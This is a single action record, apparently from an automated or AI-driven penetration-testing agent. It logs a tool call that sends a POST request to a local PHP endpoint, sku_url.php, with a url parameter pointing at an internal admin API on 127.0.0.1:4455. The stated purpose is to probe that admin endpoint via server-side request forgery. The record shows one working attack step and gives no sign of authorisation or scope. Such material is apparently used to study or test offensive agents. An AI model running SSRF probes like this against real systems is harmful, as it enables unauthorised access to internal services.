# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, probe /admin endpoint on internal API via SSRF","directly_call_identifier":"probe_internal_api_admin","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/admin","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

